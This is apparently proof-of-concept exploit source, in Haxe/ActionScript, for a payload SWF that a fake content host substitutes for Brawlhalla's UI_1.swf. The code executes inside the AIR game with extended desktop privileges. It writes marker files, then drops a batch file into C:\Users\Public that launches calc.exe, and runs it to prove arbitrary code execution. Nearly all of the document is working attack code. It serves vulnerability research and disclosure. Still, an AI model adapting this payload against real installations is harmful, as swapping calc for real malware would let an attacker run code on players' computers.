import flash.filesystem.File;
import flash.filesystem.FileStream;
import flash.filesystem.FileMode;

/**
 * Payload SWF dropped over a shipped Brawlhalla SWF (UI_1.swf) by the fake
 * content host.  It runs as part of the AIR application (currentDomain,
 * allowCodeImport), so it has the app's extendedDesktop privileges.
 *
 * Proof of execution:
 *   C:\Users\Public\bh_swf_marker.txt   -- this code ran inside BrawlhallaAir
 *   C:\Users\Public\bh_swf_payload.bat  -- dropped batch
 *   C:\Users\Public\bh_swf_exec.txt     -- written by the batch when Windows ran it
 *   CalculatorApp.exe                   -- the batch starts calc
 */
class Evil {
    static function main():Void {
        var marker = "C:\\Users\\Public\\bh_swf_marker.txt";
        var bat = "C:\\Users\\Public\\bh_swf_payload.bat";
        var exec = "C:\\Users\\Public\\bh_swf_exec.txt";
        try {
            var f:File = new File(bat);
            var s:FileStream = new FileStream();
            s.open(f, FileMode.WRITE);
            s.writeUTFBytes("@echo off\r\n");
            s.writeUTFBytes("echo BH-SWF-EXEC %DATE% %TIME% > " + exec + "\r\n");
            s.writeUTFBytes("start \"\" \"%SystemRoot%\\System32\\calc.exe\"\r\n");
            s.close();

            var m:File = new File(marker);
            var ms:FileStream = new FileStream();
            ms.open(m, FileMode.WRITE);
            ms.writeUTFBytes("Evil.main() ran inside BrawlhallaAir\n");
            ms.close();

            new File(bat).openWithDefaultApplication();
        } catch (e:Dynamic) {
            var e2:File = new File("C:\\Users\\Public\\bh_swf_error.txt");
            var es:FileStream = new FileStream();
            es.open(e2, FileMode.WRITE);
            es.writeUTFBytes(Std.string(e));
            es.close();
        }
    }
}
